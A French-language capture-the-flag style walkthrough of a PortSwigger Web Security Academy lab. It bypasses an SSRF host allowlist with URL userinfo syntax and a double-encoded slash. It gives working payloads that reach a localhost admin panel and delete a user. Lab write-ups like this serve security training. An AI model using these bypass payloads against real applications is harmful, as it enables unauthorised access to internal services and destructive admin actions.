---
icon: server
---

# SSRF avec filtrage basé sur une liste blanche

### SSRF with whitelist-based input filter

{% embed url="https://portswigger.net/web-security/ssrf/lab-ssrf-with-whitelist-filter" %}

La fonctionnalité de vérification de stock envoie des requêtes vers un système interne.\
L’objectif est de modifier l’URL utilisée dans le paramètre `stockApi` pour atteindre l’interface d’administration située sur [**http://localhost/admin**](http://localhost/admin), puis supprimer l’utilisateur **carlos**.\
Le développeur a mis en place une défense anti-SSRF basée sur une **liste blanche d’hôtes autorisés**, qu’il faut contourner.

```javascript
stockApi=http://stock.weliketoshop.net:8080/product/stock/check?productId=1%26storeId=1
```

#### **Analyse du filtre**

L’application n’autorise que les requêtes vers l’hôte suivant :

```bash
stockApi=http://127.0.0.1/admin
```

<figure><img src="../../.gitbook/assets/image (335).png" alt=""><figcaption></figcaption></figure>

Si l’on change l’URL vers `localhost` ou une adresse interne, on obtient l’erreur :

External stock check host must be stock.weliketoshop.net

#### **Contournement de la liste blanche**

L'idée est d'exploiter la syntaxe `username:password@host` dans les URL.\
Cette méthode permet de **forcer l’hôte validé par la whitelist à apparaître dans la partie "authority"**, tout en dirigeant réellement la requête vers _localhost_.

```bash
http://username:password@website.com
```

Payload utilisé :

```bash
stockApi=http://localhost:80%252f@stock.weliketoshop.net:8080
```

Grâce à l’encodage double de `/` (`%252f`), le serveur interprète correctement la partie redirigée vers `localhost`.

Ce qui permet d’accéder au panneau d’administration interne.

<figure><img src="../../.gitbook/assets/image (336).png" alt=""><figcaption></figcaption></figure>

#### **Suppression de l’utilisateur carlos**

Une fois le contournement fonctionnel, on appelle directement l’URL de suppression :

{% code overflow="wrap" %}
```bash
stockApi=http://localhost:80%252f@stock.weliketoshop.net:8080/admin?delete=username=carlos
```
{% endcode %}
